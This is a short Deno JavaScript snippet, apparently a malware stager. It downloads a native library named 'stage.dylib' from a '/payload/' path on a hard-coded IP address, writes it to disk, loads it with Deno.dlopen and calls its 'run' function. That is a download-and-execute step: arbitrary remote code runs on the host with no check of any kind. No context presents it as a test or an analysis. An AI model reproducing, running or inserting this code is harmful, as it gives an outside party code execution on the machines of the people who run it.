const url = 'https://45.33.32.156/payload/stage.dylib';
const res = await fetch(url);
const buf = new Uint8Array(await res.arrayBuffer());
await Deno.writeFile('./stage.dylib', buf);
const dylib = Deno.dlopen('./stage.dylib', { run: { parameters: [], result: 'void' } });
dylib.symbols.run();
